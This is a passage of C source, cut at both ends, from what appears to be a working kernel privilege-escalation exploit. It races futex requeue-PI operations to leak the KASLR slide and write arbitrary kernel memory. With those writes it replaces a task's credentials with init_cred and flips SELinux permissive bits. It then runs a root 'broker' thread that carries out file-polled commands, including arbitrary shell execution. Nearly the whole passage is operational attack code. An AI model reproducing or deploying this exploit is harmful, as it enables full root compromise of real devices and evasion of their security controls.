        if (de->d_name[0] < '1' || de->d_name[0] > '9') continue;
        char *endp = NULL;
        long pid = strtol(de->d_name, &endp, 10);
        if (!endp || *endp || pid <= 0) continue;
        if (g_bk_olen > BK_BUF_SZ - 2048 || n >= 200) break;
        char p[64], st[1024];
        char name[64] = "", state[8] = "", ppid[16] = "", uid[16] = "";
        snprintf(p, sizeof p, "/proc/%ld/status", pid);
        int fd = open(p, O_RDONLY | O_CLOEXEC);
        if (fd >= 0) {
            int r = (int)read(fd, st, sizeof st - 1);
            close(fd);
            if (r > 0) {
                st[r] = 0;
                bk_status_field(st, "Name:", name, sizeof name, 1);
                bk_status_field(st, "State:", state, sizeof state, 1);
                bk_status_field(st, "PPid:", ppid, sizeof ppid, 1);
                bk_status_field(st, "Uid:", uid, sizeof uid, 1);
            }
        }
        char cmd[256] = "";
        snprintf(p, sizeof p, "/proc/%ld/cmdline", pid);
        fd = open(p, O_RDONLY | O_CLOEXEC);
        if (fd >= 0) {
            int r = (int)read(fd, cmd, sizeof cmd - 1);
            close(fd);
            if (r > 0) {
                cmd[r] = 0;
                for (int i = 0; i < r - 1; i++)
                    if (cmd[i] == 0) cmd[i] = ' ';
                while (r > 0 && (cmd[r - 1] == 0 || cmd[r - 1] == '\n'))
                    cmd[--r] = 0;
            }
        }
        bko("pid=%ld ppid=%s state=%s uid=%s name='%s' cmd='%s'\n", pid,
            ppid[0] ? ppid : "?", state[0] ? state : "?", uid[0] ? uid : "?",
            name, cmd);
        n++;
    }
    closedir(d);
    bko("ps done n=%d\n", n);
}

static void bk_exec_line(char *line) {
    g_bk_olen = 0;
    char *p = line;
    while (*p == ' ' || *p == '\t') p++;
    char cmd[32] = "";
    const char *rest = NULL;
    if (!bk_next_tok(p, cmd, sizeof cmd, &rest) || !cmd[0]) {
        bko("ERR empty\n");
        bk_finish();
        return;
    }
    while (rest && (*rest == ' ' || *rest == '\t')) rest++;
    const char *r = rest ? rest : "";
    char tok[512] = "";
    const char *rest2 = NULL;
    if (!strcmp(cmd, "id") || !strcmp(cmd, "ping")) {
        char ctx[64] = "";
        int cf = open("/proc/thread-self/attr/current", O_RDONLY | O_CLOEXEC);
        if (cf >= 0) {
            int n = (int)read(cf, ctx, sizeof(ctx) - 1);
            if (n > 0) ctx[n] = 0;
            close(cf);
            char *nl = strchr(ctx, '\n');
            if (nl) *nl = 0;
        }
        /* T is a thread of the main process: getpid() = tgid (main pid),
         * gettid() = T's tid; kernel task->pid was zeroed for T (HKIP gate)
         * so kpid=0 is the kernel-side pid of this thread. */
        bko("uid=%d euid=%d gid=%d tgid=%d tid=%d kpid=0 ctx='%s'\n",
            (int)syscall(__NR_getuid), (int)syscall(__NR_geteuid),
            (int)syscall(__NR_getgid), (int)getpid(),
            (int)syscall(__NR_gettid), ctx);
    } else if (!strcmp(cmd, "ls")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        if (!tok[0]) bko("ERR usage: ls <path>\n");
        else bk_ls(tok);
    } else if (!strcmp(cmd, "stat")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        if (!tok[0]) bko("ERR usage: stat <path>\n");
        else bk_stat(tok);
    } else if (!strcmp(cmd, "cat")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        if (!tok[0]) bko("ERR usage: cat <path>\n");
        else bk_cat(tok);
    } else if (!strcmp(cmd, "hex")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        if (!tok[0]) { bko("ERR usage: hex <path> [off] [len]\n"); }
        else {
            char a[32] = "", b[32] = "";
            bk_next_tok(rest2, a, sizeof a, &rest2);
            bk_next_tok(rest2, b, sizeof b, &rest2);
            long off = a[0] ? strtol(a, NULL, 0) : 0;
            long len = b[0] ? strtol(b, NULL, 0) : 256;
            bk_hex(tok, off, len);
        }
    } else if (!strcmp(cmd, "write") || !strcmp(cmd, "append")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        const char *text = rest2 ? rest2 : "";
        if (*text == ' ') text++;
        if (!tok[0]) bko("ERR usage: write <path> <text>\n");
        else bk_write_text(tok, text, !strcmp(cmd, "append"));
    } else if (!strcmp(cmd, "writehex")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        const char *hex = rest2 ? rest2 : "";
        if (*hex == ' ') hex++;
        if (!tok[0]) bko("ERR usage: writehex <path> <hex>\n");
        else bk_write_hex(tok, hex);
    } else if (!strcmp(cmd, "mkdir")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        char m[16] = "";
        bk_next_tok(rest2, m, sizeof m, &rest2);
        mode_t mode = m[0] ? (mode_t)strtol(m, NULL, 8) : 0755;
        if (!tok[0]) bko("ERR usage: mkdir <path> [mode]\n");
        else bko("mkdir=%d errno=%d\n", mkdir(tok, mode), errno);
    } else if (!strcmp(cmd, "chmod")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        char m[16] = "";
        bk_next_tok(rest2, m, sizeof m, &rest2);
        if (!tok[0] || !m[0]) bko("ERR usage: chmod <path> <mode>\n");
        else bko("chmod=%d errno=%d\n", chmod(tok, (mode_t)strtol(m, NULL, 8)), errno);
    } else if (!strcmp(cmd, "unlink")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        if (!tok[0]) bko("ERR usage: unlink <path>\n");
        else bko("unlink=%d errno=%d\n", unlink(tok), errno);
    } else if (!strcmp(cmd, "rmdir")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        if (!tok[0]) bko("ERR usage: rmdir <path>\n");
        else bko("rmdir=%d errno=%d\n", rmdir(tok), errno);
    } else if (!strcmp(cmd, "sync")) {
        sync();
        bko("sync ok\n");
    } else if (!strcmp(cmd, "set")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        const char *val = rest2 ? rest2 : "";
        if (*val == ' ') val++;
        if (!tok[0]) bko("ERR usage: set <path> <value>\n");
        else {
            int fd = open(tok, O_WRONLY | O_CLOEXEC);
            if (fd < 0) bko("ERR open errno=%d\n", errno);
            else {
                int w = bk_wr_all(fd, val, strlen(val));
                int we = errno;
                close(fd);
                if (w) bko("ERR write errno=%d\n", we);
                else bko("ok n=%zu\n", strlen(val));
            }
        }
    } else if (!strcmp(cmd, "probe")) {
        bk_probe();
    } else if (!strcmp(cmd, "ps")) {
        bk_ps();
    } else if (!strcmp(cmd, "kill")) {
        bk_next_tok(r, tok, sizeof tok, &rest2);
        char s[16] = "";
        bk_next_tok(rest2, s, sizeof s, &rest2);
        if (!tok[0]) bko("ERR usage: kill <pid> [signal]\n");
        else {
            long pid = strtol(tok, NULL, 10);
            int sig = s[0] ? (int)strtol(s, NULL, 10) : 15;
            if (pid <= 1 || pid == (long)getpid())
                bko("ERR refuse pid=%ld (<=1 or self)\n", pid);
            else {
                errno = 0;
                int kr = (int)kill((pid_t)pid, sig);
                bko("kill pid=%ld sig=%d r=%d errno=%d\n", pid, sig, kr,
                    kr < 0 ? errno : 0);
            }
        }
    } else if (!strcmp(cmd, "ctest") || !strcmp(cmd, "fsc")) {
        bk_ctest();
    } else if (!strcmp(cmd, "forktest")) {
        bk_forktest();
    } else if (!strcmp(cmd, "exectest")) {
        bk_exectest();
    } else if (!strcmp(cmd, "exec")) {
        if (!r[0]) bko("ERR usage: exec <command>\n");
        else bk_exec_cmd(r);
    } else if (!strcmp(cmd, "help")) {
        bko("cmds: id ls stat cat hex write append writehex mkdir chmod unlink "
            "rmdir sync set probe ctest ps kill forktest exectest exec help\n"
            "exec <cmd> runs sh -c, writes out to %s, __RC to %s, exits\n",
            BK_EXEC_OUT, BK_DONE_PATH);
    } else {
        bko("ERR unknown cmd '%s'\n", cmd);
    }
    bk_finish();
}

/* returns 1 if a command was processed */
static int bk_poll(void) {
    int fd = open(BK_CMD_PATH, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return 0;
    ssize_t n = read(fd, g_bk_line, sizeof(g_bk_line) - 1);
    int e = errno;
    close(fd);
    if (n <= 0) {
        /* empty/truncated window: leave file for next poll (unless really
         * empty after being left behind, which is harmless) */
        if (n == 0 && e == 0) return 0;
        return 0;
    }
    unlink(BK_CMD_PATH);
    g_bk_line[n] = 0;
    while (n > 0 && (g_bk_line[n - 1] == '\n' || g_bk_line[n - 1] == '\r'))
        g_bk_line[--n] = 0;
    if (n == 0) return 1;
    printf("[bk] cmd '%s' t=%llums\n", g_bk_line,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    bk_exec_line(g_bk_line);
    return 1;
}

static void s7_t_loop(void) {
    for (;;) {
        int c = __atomic_load_n(&g_s7_cmd, __ATOMIC_ACQUIRE);
        if (c >= 1 && !__atomic_load_n(&g_s7_prep_done, __ATOMIC_ACQUIRE)) {
            s7_t_keyprep();
            __atomic_store_n(&g_s7_prep_done, 1, __ATOMIC_RELEASE);
        } else if (c >= 2 && !__atomic_load_n(&g_s7_verify_done, __ATOMIC_ACQUIRE)) {
            s7_t_verify();
            __atomic_store_n(&g_s7_verify_done, 1, __ATOMIC_RELEASE);
        } else if (__atomic_load_n(&g_s7_verify_done, __ATOMIC_ACQUIRE)) {
            if (bk_poll()) continue;
            bk_reap();
        }
        usleep(1000);
    }
}

/* waiter thread that, after stamping round 0, waits for a carrier command and
 * then re-enters FUTEX_WAIT_REQUEUE_PI at the same stack depth so the kernel
 * writes waiter->task = current at the address learned from round 0.  It then
 * stays asleep (long timeout) so the stack word is not overwritten. */
static void *s6_combo_waiter_fn(void *arg) {
    (void)arg;
    pin_cpu(g_s3_waiter_cpu);
    uint32_t *pw = g_s3_pwait, *pt = g_s3_ptarget, *pch = g_s3_pchain;
    int tid = (int)syscall(__NR_gettid);
    g_s3_t_tid = tid;
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    s3_block_signals();
    if (futex6(pch, 6 /*LOCK_PI*/ | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0)) {
        printf("[s6c] waiter LOCK_PI(chain) failed errno=%d\n", errno);
        return NULL;
    }
    __atomic_store_n(&g_s3_t_ready, 1, __ATOMIC_RELEASE);
    while (!__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE))
        s3_cpu_relax();
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    ts.tv_sec += 2;
    __atomic_store_n(&g_s3_t_waiting, 1, __ATOMIC_RELEASE);
    long wr = futex6(pw, 11 /*WAIT_REQUEUE_PI*/ | FUTEX_PRIVATE_FLAG,
                     0, &ts, pt, 0);
    g_s3_wait_ret = (int)wr;
    g_s3_wait_errno = errno;
    s3_touch_fpu();
    s3_touch_fpu();
    for (int i = 0; i < g_s3_drain_loops; i++) {
        (void)syscall(__NR_getpid);
        s3_cpu_relax();
    }
    s3_build_stamp(g_s3_lock_addr);
    setsockopt(fd, 0 /*IPPROTO_IP*/, 43 /*MCAST_BLOCK_SOURCE*/, g_s3_stamp, 0x108);
    __atomic_store_n(&g_s3_stamped, 1, __ATOMIC_RELEASE);
    /* round 0 done: spin in userspace until main arms the carrier phase */
    while (!__atomic_load_n(&g_s6_carrier_cmd, __ATOMIC_ACQUIRE))
        s3_cpu_relax();
    /* phase 2: same futex waiter stack slots, no stamp.  EDEADLK rollback
     * leaves this waiter's task=current in T's stack and T asleep. */
    uint32_t *pw2 = g_s3_pwait, *pt2 = g_s3_ptarget, *pch2 = g_s3_pchain;
    if (futex6(pch2, 6 /*LOCK_PI*/ | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0))
        __atomic_store_n(&g_s6_carrier_err, 1, __ATOMIC_RELEASE);
    __atomic_store_n(&g_s3_t_ready, 1, __ATOMIC_RELEASE);
    while (!__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE))
        s3_cpu_relax();
    struct timespec ts2;
    clock_gettime(CLOCK_MONOTONIC, &ts2);
    ts2.tv_sec += 12;   /* main needs ~10.6s for leak + pid0 + cred + gidfix */
    __atomic_store_n(&g_s3_t_waiting, 1, __ATOMIC_RELEASE);
    long wr2 = futex6(pw2, 11 /*WAIT_REQUEUE_PI*/ | FUTEX_PRIVATE_FLAG,
                      0, &ts2, pt2, 0);
    g_s3_wait_ret = (int)wr2;
    g_s3_wait_errno = errno;
    __atomic_store_n(&g_s6_carrier_done, 2, __ATOMIC_RELEASE);
    /* spin until main has finished pid0 + real_cred + cred + gidfix */
    while (!__atomic_load_n(&g_s6_rootgo, __ATOMIC_ACQUIRE))
        s3_cpu_relax();
    long ru = syscall(__NR_getuid);
    __atomic_store_n(&g_s6_t_uid, (int)ru, __ATOMIC_RELAXED);
    long re = syscall(__NR_geteuid);
    __atomic_store_n(&g_s6_t_euid, (int)re, __ATOMIC_RELAXED);
    long rg = syscall(__NR_getgid);
    __atomic_store_n(&g_s6_t_gid, (int)rg, __ATOMIC_RELAXED);
    /* NOTE: do NOT call setuid(0) here.  While T's cred SID is kernel (679),
     * any capability check before s6d sets the permissive_map bit goes through
     * SELinux with enforcing (kernel domain is not permissive yet) and caches
     * a DENIED avc node for (kernel,kernel,capability); that cached node would
     * keep denying dac_read_search/dac_override even after stage 6d flips the
     * permissive map.  The HKIP prepare_creds/setuid test is deferred to
     * s7_t_verify(), after the map is in place. */
    g_s6_t_suid_ret = -98;
    g_s6_t_suid_err = 0;
    __atomic_store_n(&g_s6_t_done, 1, __ATOMIC_RELEASE);
    /* stay alive as the root agent; service stage 7 keyring handoff and
     * (later stages) root broker commands from main */
    s7_t_loop();
    return NULL;
}

static int s6_do_round(uint64_t S, uint32_t slot, uint64_t pc, uint64_t right,
                       uint64_t left, uint64_t task, int combo,
                       uint64_t *out_waiter) {
    if (g_s6_nrounds >= 32) return 90;
    uint32_t *w = g_s6_rw[g_s6_nrounds++];
    w[0] = w[1] = w[2] = 0;
    s3_reset_round(&w[0], &w[1], &w[2]);
    g_s3_lock_addr = S + slot;
    g_s3_pc = pc;
    g_s3_right = right;
    g_s3_left = left;
    g_s3_task = task;
    g_s3_prio = 139;
    pin_cpu(1);
    pthread_t th_t, th_f, th_g;
    if (pthread_create(&th_t, NULL, combo ? s6_combo_waiter_fn : s3_waiter_fn, NULL)) {
        printf("[s6] round: pthread T failed\n");
        return 91;
    }
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE)) {
        printf("[s6] round: T not ready\n");
        return 92;
    }
    if (pthread_create(&th_f, NULL, s3_owner_fn, NULL)) {
        printf("[s6] round: pthread F failed\n");
        return 91;
    }
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE)) {
        printf("[s6] round: F not started\n");
        return 92;
    }
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_t_waiting, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    usleep(20000);
    if (pthread_create(&th_g, NULL, s3_trigger_fn, NULL)) {
        printf("[s6] round: pthread G failed\n");
        return 91;
    }
    errno = 0;
    long rr = futex6(g_s3_pwait, 12 /*CMP_REQUEUE_PI*/ | FUTEX_PRIVATE_FLAG,
                     1, (void *)1, g_s3_ptarget, 0);
    int rre = errno;
    for (int i = 0; i < 8000 && !__atomic_load_n(&g_s3_stamped, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_stamped, __ATOMIC_ACQUIRE)) {
        printf("[s6] round: stamp timeout (cmp ret=%ld errno=%d)\n", rr, rre);
        return 93;
    }
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE)) {
        printf("[s6] round: TRIGGER HANG cmp=%ld/%d\n", rr, rre);
        fflush(stdout);
        return 94;
    }
    usleep(30000);
    uint64_t wr = 0;
    if (g_s6_sfd >= 0) {
        uint8_t *buf = malloc(SPRAY_LEN);
        if (buf && s6_peek_fd(g_s6_sfd, buf) == 0)
            wr = *(uint64_t *)(buf + slot + S3_PH_OFF + 8);
        free(buf);
    }
    g_s6_last_waiter = wr;
    if (out_waiter) *out_waiter = wr;
    printf("[s6] round%d slot=%#x pc=%#llx r=%#llx l=%#llx cmp=%ld/%d "
           "trig=%d/%d waiter=%#llx t=%llums\n",
           g_s6_nrounds - 1, slot, (unsigned long long)pc,
           (unsigned long long)right, (unsigned long long)left,
           rr, rre, g_s3_trig_ret, g_s3_trig_errno,
           (unsigned long long)wr, (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    if (!combo) {
        __atomic_store_n(&g_s3_park, 1, __ATOMIC_RELEASE);
        usleep(50000);
    }
    return 0;
}

static int s6_oracle(uint64_t S) {
    uint8_t *buf = malloc(SPRAY_LEN);
    if (!buf) return 1;
    g_s6_sfd = -1;
    pin_cpu(1);
    if (g_verify_s) {
        int rc = s6_do_round(S, S3_LOCK0, S + S3_P_OFF, 0, 0, 0, 0, NULL);
        if (rc) { free(buf); return rc; }
        g_s6_sfd = s6_find_s_sock(S, S3_LOCK0 + S3_PH_OFF + 8, 0);
        if (g_s6_sfd < 0) {
            printf("[s6] PROBE_FAIL: no socket shows ph->rb_right write\n");
            fflush(stdout);
            free(buf);
            return 4;
        }
        printf("[s6] PROBE_OK sfd=%d waiter=%#llx t=%llums\n", g_s6_sfd,
               (unsigned long long)g_s6_last_waiter,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
    }
    int rc = s6_do_round(S, S3O_OLOCK_OFF, S + S3_P_OFF, 0, 0,
                         S + S3O_A_OFF, 0, NULL); /* W->task = A (fake pi task, prio 50) */
    if (rc) { free(buf); return rc; }
    if (g_s6_sfd < 0) {
        g_s6_sfd = s6_find_s_sock(S, X27_TASK_SCHED_CLASS_OFF,
                                  S + S3O_OLDCLS_OFF);
        if (g_s6_sfd < 0) {
            printf("[s6] FAIL: S socket not found after oracle\n");
            free(buf);
            return 5;
        }
    }
    if (s6_peek_fd(g_s6_sfd, buf)) {
        printf("[s6] peek S failed\n");
        free(buf);
        return 5;
    }
    uint64_t cls = *(uint64_t *)(buf + S3O_OWNER_OFF + X27_TASK_SCHED_CLASS_OFF);
    uint64_t slide = cls - X27_RT_SCHED_CLASS;
    int aligned = ((slide & (X27_KASLR_SLIDE_ALIGN - 1)) == 0);
    printf("[s6] oracle cls=%#llx link=%#llx slide=%#llx 2M=%d\n",
           (unsigned long long)cls, (unsigned long long)X27_RT_SCHED_CLASS,
           (unsigned long long)slide, aligned);
    if (!(cls > 0xFFFFFF8000000000ULL && aligned && slide <= 0x1fffe00000ULL)) {
        printf("[s6] ORACLE_FAIL\n");
        fflush(stdout);
        free(buf);
        return 3;
    }
    g_s6_slide = slide;
    printf("[s6] SLIDE_OK slide=%#llx init_cred=%#llx bootid_data=%#llx t=%llums\n",
           (unsigned long long)slide,
           (unsigned long long)(X27_INIT_CRED + slide),
           (unsigned long long)(X27_BOOTID_DATA + slide),
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    free(buf);
    return 0;
}

static int s6_test_writes(uint64_t S, int combo0) {
    uint8_t *buf = malloc(SPRAY_LEN);
    if (!buf) return 1;
    uint64_t bid = X27_BOOTID_DATA + g_s6_slide;
    int rc, ok = 0;
    /* ---- test L: left variant  *(L=bid) = PC   (side write at PC+8 = L) ---- */
    uint64_t pcL = S + S6_MAGIC_L;
    uint64_t w0 = 0;
    rc = s6_do_round(S, s6_slots[0], pcL, 0, bid, 0, combo0, &w0);
    if (rc) { free(buf); return rc; }
    if (combo0) g_s6_combo_waiter = w0;
    uint8_t raw[16];
    if (s6_read_bootid(raw)) { printf("[s6] TEST_L read bootid failed\n"); }
    else {
        uint64_t r0 = s6_le64(raw), r1 = s6_le64(raw + 8);
        printf("[s6] TEST_L boot_id: [0]=%#llx [1]=%#llx (want mag=%#llx, "
               "side=%#llx) -> %s\n",
               (unsigned long long)r0, (unsigned long long)r1,
               (unsigned long long)S6_MAGIC_L_VAL, (unsigned long long)bid,
               (r0 == S6_MAGIC_L_VAL && r1 == bid) ? "OK" : "MISMATCH");
        if (r0 == S6_MAGIC_L_VAL && r1 == bid) ok |= 1;
    }
    fflush(stdout);
    /* ---- test R: right variant  *(bid) = R=A2 ; *(A2) = pc=bid-8 ---- */
    uint64_t A2 = S + S6_MAGIC_R;
    rc = s6_do_round(S, s6_slots[1], bid - 8, A2, 0, 0, 0, NULL);
    if (rc) { free(buf); return rc; }
    if (s6_read_bootid(raw)) { printf("[s6] TEST_R read bootid failed\n"); }
    else {
        uint64_t r0 = s6_le64(raw), r1 = s6_le64(raw + 8);
        printf("[s6] TEST_R boot_id: [0]=%#llx [1]=%#llx (want pc=%#llx, "
               "orig+8=%#llx) -> %s\n",
               (unsigned long long)r0, (unsigned long long)r1,
               (unsigned long long)(bid - 8),
               (unsigned long long)S6_MAGIC_R2_VAL,
               (r0 == bid - 8 && r1 == S6_MAGIC_R2_VAL) ? "OK" : "MISMATCH");
        if (r0 == bid - 8 && r1 == S6_MAGIC_R2_VAL) ok |= 2;
    }
    fflush(stdout);
    /* ---- test Z: leaf-zero  *(S+S6_MAGIC_Z) = 0 ---- */
    uint64_t zt = S + S6_MAGIC_Z;
    rc = s6_do_round(S, s6_slots[2], zt - 8, 0, 0, 0, 0, NULL);
    if (rc) { free(buf); return rc; }
    if (s6_peek_fd(g_s6_sfd, buf)) { printf("[s6] TEST_Z peek failed\n"); }
    else {
        uint64_t zv = *(uint64_t *)(buf + S6_MAGIC_Z);
        uint64_t z2 = *(uint64_t *)(buf + S6_MAGIC_Z + 8);
        printf("[s6] TEST_Z S[%#x]=%#llx (want 0), neighbour=%#llx -> %s\n",
               S6_MAGIC_Z, (unsigned long long)zv, (unsigned long long)z2,
               (zv == 0) ? "OK" : "MISMATCH");
        if (zv == 0) ok |= 4;
    }
    fflush(stdout);
    printf("[s6] WRITE_TESTS mask=%d (%s)\n", ok,
           ok == 7 ? "ALL_OK" : "PARTIAL");
    fflush(stdout);
    free(buf);
    return ok == 7 ? 0 : 6;
}

static int s6_cred_stage(uint64_t S, uint64_t task) {
    uint64_t init_cred = X27_INIT_CRED + g_s6_slide;
    uint64_t pid_addr = task + X27_TASK_PID_OFF;
    int rc;
    printf("[s6c] task=%#llx init_cred=%#llx pid@%#llx t=%llums\n",
           (unsigned long long)task, (unsigned long long)init_cred,
           (unsigned long long)pid_addr, (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    /* 1. pid=0 (and tgid=0): HKIP prepare_creds gate uses pid==0 */
    rc = s6_do_round(S, s6_slots[4], pid_addr - 8, 0, 0, 0, 0, NULL);
    if (rc) { printf("[s6c] pid0 round failed rc=%d\n", rc); fflush(stdout); return rc; }
    printf("[s6c] pid0 ok t=%llums\n", (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    /* 2. real_cred = init_cred (left variant: *(L)=pc, side *(pc+8)=L) */
    rc = s6_do_round(S, s6_slots[5], init_cred, 0,
                     task + X27_TASK_REAL_CRED_OFF, 0, 0, NULL);
    if (rc) { printf("[s6c] real_cred round failed rc=%d\n", rc); fflush(stdout); return rc; }
    printf("[s6c] real_cred ok t=%llums\n", (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    /* 3. cred = init_cred */
    rc = s6_do_round(S, s6_slots[6], init_cred, 0,
                     task + X27_TASK_CRED_OFF, 0, 0, NULL);
    if (rc) { printf("[s6c] cred round failed rc=%d\n", rc); fflush(stdout); return rc; }
    printf("[s6c] cred ok t=%llums\n", (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    /* 4. gidfix: *(init_cred+8)=0 (clears side-written gid/suid) */
    rc = s6_do_round(S, s6_slots[7], init_cred, 0, 0, 0, 0, NULL);
    if (rc) { printf("[s6c] gidfix round failed rc=%d\n", rc); fflush(stdout); return rc; }
    printf("[s6c] gidfix ok t=%llums\n", (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    /* 5. release carrier T and collect its credential view */
    __atomic_store_n(&g_s6_rootgo, 1, __ATOMIC_RELEASE);
    int i;
    for (i = 0; i < 5000 && !__atomic_load_n(&g_s6_t_done, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    int done = __atomic_load_n(&g_s6_t_done, __ATOMIC_ACQUIRE);
    int uid = __atomic_load_n(&g_s6_t_uid, __ATOMIC_RELAXED);
    int euid = __atomic_load_n(&g_s6_t_euid, __ATOMIC_RELAXED);
    int gid = __atomic_load_n(&g_s6_t_gid, __ATOMIC_RELAXED);
    int sr = __atomic_load_n(&g_s6_t_suid_ret, __ATOMIC_RELAXED);
    int se = __atomic_load_n(&g_s6_t_suid_err, __ATOMIC_RELAXED);
    printf("[s6c] ROOT_CHECK done=%d uid=%d euid=%d gid=%d setuid0=%d/%d -> %s t=%llums\n",
           done, uid, euid, gid, sr, se,
           (done && uid == 0 && euid == 0) ? "ROOT_OK" : "ROOT_FAIL",
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    if (!done) return 6;
    if (uid != 0 || euid != 0) return 7;
    return 0;
}

/* stage 6d: set SELinux permissive_map for kernel (679) + shell (1054).
 *   ebitmap_get_bit(&policydb.permissive_map, scontext->type):
 *     highbit(u32)@+8 must be >= type; node@+0 = fake node (window 0x180).
 *   W1  right: pc=pd_node-8, R=ebm  -> *(pd_node)=ebm ; *(ebm)=pd_node-8
 *   W1b leaf : pc=ebm-8           -> *(ebm)=0 (clear dirty node->next)
 *   W2  right: pc=pd_hibit-8, R=scr -> *(pd_hibit)=scr (low32>type) ; *(scr)=pd_hibit-8
 * All three use separate fresh locks (each 0x80-slot); fresh leaf-zero was
 * verified in TEST_Z, and avoiding a lock that already holds W removes any
 * dependency on rb-tree reuse semantics. */
static int s6d_stage(uint64_t S) {
    uint8_t *buf = malloc(SPRAY_LEN);
    if (!buf) return 1;
    uint64_t pd_node = X27_PD_PERM_NODE + g_s6_slide;
    uint64_t pd_hibit = X27_PD_PERM_HIBIT + g_s6_slide;
    uint64_t ebm = S + S6D_EBM_OFF;
    uint64_t scr = S + S6D_SCR_OFF;
    while ((uint32_t)scr <= X27_TYPE_SHELL) scr += 8; /* highbit u32 > max type */
    uint32_t scr_off = (uint32_t)(scr - S);
    int rc, w1 = 0, w1b = 0, w2 = 0;
    uint64_t w1se = 0, w1phr = 0, nxt = 1, w2se = 0, w2phr = 0;
    printf("[s6d] start pd_node=%#llx pd_hibit=%#llx ebm=%#llx scr=%#llx "
           "(off=%#x low32=%#x) startbit=%llu maps[0]=%#llx maps[5]=%#llx t=%llums\n",
           (unsigned long long)pd_node, (unsigned long long)pd_hibit,
           (unsigned long long)ebm, (unsigned long long)scr, scr_off,
           (unsigned)(uint32_t)scr, (unsigned long long)S6D_STARTBIT,
           (unsigned long long)(1ULL << (X27_TYPE_KERNEL - S6D_STARTBIT)),
           (unsigned long long)(1ULL << (X27_TYPE_SHELL - S6D_STARTBIT - 5 * 64)),
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    /* W1 */
    rc = s6_do_round(S, S6D_W1_SLOT, pd_node - 8, ebm, 0, 0, 0, NULL);
    if (rc) { printf("[s6d] W1 round failed rc=%d\n", rc); fflush(stdout); free(buf); return rc; }
    if (s6_peek_fd(g_s6_sfd, buf) == 0) {
        w1se = *(uint64_t *)(buf + S6D_EBM_OFF);
        w1phr = *(uint64_t *)(buf + S6D_W1_SLOT + S3_PH_OFF + 8);
        w1 = (w1se == pd_node - 8 && w1phr != 0 && w1phr == g_s6_last_waiter);
    } else printf("[s6d] W1 peek failed\n");
    printf("[s6d] W1 ph_right=%#llx waiter=%#llx next/ebm=%#llx (want %#llx) -> %s\n",
           (unsigned long long)w1phr, (unsigned long long)g_s6_last_waiter,
           (unsigned long long)w1se, (unsigned long long)(pd_node - 8),
           w1 ? "OK" : "FAIL");
    fflush(stdout);
    /* W1b (fresh lock too: avoids re-stamping a lock whose tree already holds W) */
    if (w1) {
        rc = s6_do_round(S, S6D_W1B_SLOT, ebm - 8, 0, 0, 0, 0, NULL);
        if (rc) { printf("[s6d] W1b round failed rc=%d\n", rc); fflush(stdout); free(buf); return rc; }
        if (s6_peek_fd(g_s6_sfd, buf) == 0) {
            nxt = *(uint64_t *)(buf + S6D_EBM_OFF);
            w1b = (nxt == 0);
            printf("[s6d] W1b next=%#llx -> %s\n", (unsigned long long)nxt,
                   w1b ? "OK" : "FAIL");
        } else printf("[s6d] W1b peek failed\n");
        fflush(stdout);
    }
    /* W2 */
    if (w1 && w1b) {
        rc = s6_do_round(S, S6D_W2_SLOT, pd_hibit - 8, scr, 0, 0, 0, NULL);
        if (rc) { printf("[s6d] W2 round failed rc=%d\n", rc); fflush(stdout); free(buf); return rc; }
        if (s6_peek_fd(g_s6_sfd, buf) == 0) {
            w2se = *(uint64_t *)(buf + scr_off);
            w2phr = *(uint64_t *)(buf + S6D_W2_SLOT + S3_PH_OFF + 8);
            w2 = (w2se == pd_hibit - 8 && w2phr != 0 && w2phr == g_s6_last_waiter);
            printf("[s6d] W2 hibit=(u32)%#x side=%#llx (want %#llx) "
                   "ph_right=%#llx -> %s\n",
                   (unsigned)(uint32_t)scr, (unsigned long long)w2se,
                   (unsigned long long)(pd_hibit - 8),
                   (unsigned long long)w2phr, w2 ? "OK" : "FAIL");
        } else printf("[s6d] W2 peek failed\n");
        fflush(stdout);
    }
    if (w1 && w1b && w2) {
        if (s6_peek_fd(g_s6_sfd, buf) == 0) {
            uint64_t *e = (uint64_t *)(buf + S6D_EBM_OFF);
            printf("[s6d] EBM dump next=%#llx maps0=%#llx maps5=%#llx "
                   "startbit=%u\n",
